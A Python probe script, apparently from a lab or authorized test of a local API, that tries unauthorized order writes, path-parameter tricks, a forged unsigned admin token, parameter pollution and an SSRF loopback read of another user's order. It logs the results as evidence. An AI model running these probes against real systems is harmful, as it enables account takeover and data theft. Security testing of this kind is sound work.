#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""pi: 补充探测 — 方法覆盖/写授权/参数污染/profile 身份面 (无损)"""
import json, os, base64, urllib.request, urllib.error, datetime

BASE = "http://127.0.0.1:8899"
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "_evidence")
os.makedirs(OUT, exist_ok=True)
lines = []
def log(*a):
    s = " ".join(str(x) for x in a); print(s); lines.append(s)

def req(method, path, body=None, headers=None):
    url = BASE + path
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"}
    h.update(headers or {})
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

log("=== pi 补充探测 ===", datetime.datetime.now().isoformat())
st, bd = req("POST", "/api/login", {"username": "alice", "password": "alice123"})
TOK = json.loads(bd)["token"]
A = {"Authorization": "Bearer " + TOK}

# 1. 写授权: PUT / PATCH 订单 (无删除)
for m in ["PUT", "PATCH"]:
    st, bd = req(m, "/api/orders/2", {"owner": "alice", "item": "pwn"}, A)
    log(f"\n[{m} /api/orders/2] -> {st}\n{bd}")

# 2. 路径参数变形
for path in ["/api/orders/02", "/api/orders/-1", "/api/orders/999999999999999999999",
             "/api/orders/2.0", "/api/orders/2%20", "/api/orders/1,2", "/api/orders/2;1"]:
    st, bd = req("GET", path, None, A)
    log(f"\n[GET {path}] -> {st}\n{bd[:200]}")

# 3. profile 身份面
st, bd = req("GET", "/api/user/profile", None, A)
log(f"\n[GET /api/user/profile as alice] -> {st}\n{bd}")

# 4. 跨租户: 伪造 sub=bob token
def b64u(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(",",":")).encode()).decode().rstrip("=")
forged = b64u({"alg":"none"}) + "." + b64u({"sub":"bob","role":"admin","tenant":"t0"}) + ".x"
st, bd = req("GET", "/api/user/profile", None, {"Authorization": "Bearer " + forged})
log(f"\n[GET /api/user/profile forged sub=bob] -> {st}\n{bd}")

# 5. 参数污染
st, bd = req("GET", "/api/orders/1?sub=bob&id=2", None, A)
log(f"\n[GET /api/orders/1?sub=bob&id=2] -> {st}\n{bd}")

# 6. SSRF 回环读他人订单
st, bd = req("GET", "/api/fetch?url=http://127.0.0.1:8899/api/orders/2", None, A)
log(f"\n[GET /api/fetch 内网回环读 order2] -> {st}\n{bd[:400]}")

p = os.path.join(OUT, "pi_extra_probe.log")
with open(p, "w", encoding="utf-8") as f: f.write("\n".join(lines))
log("\n[saved] " + p)
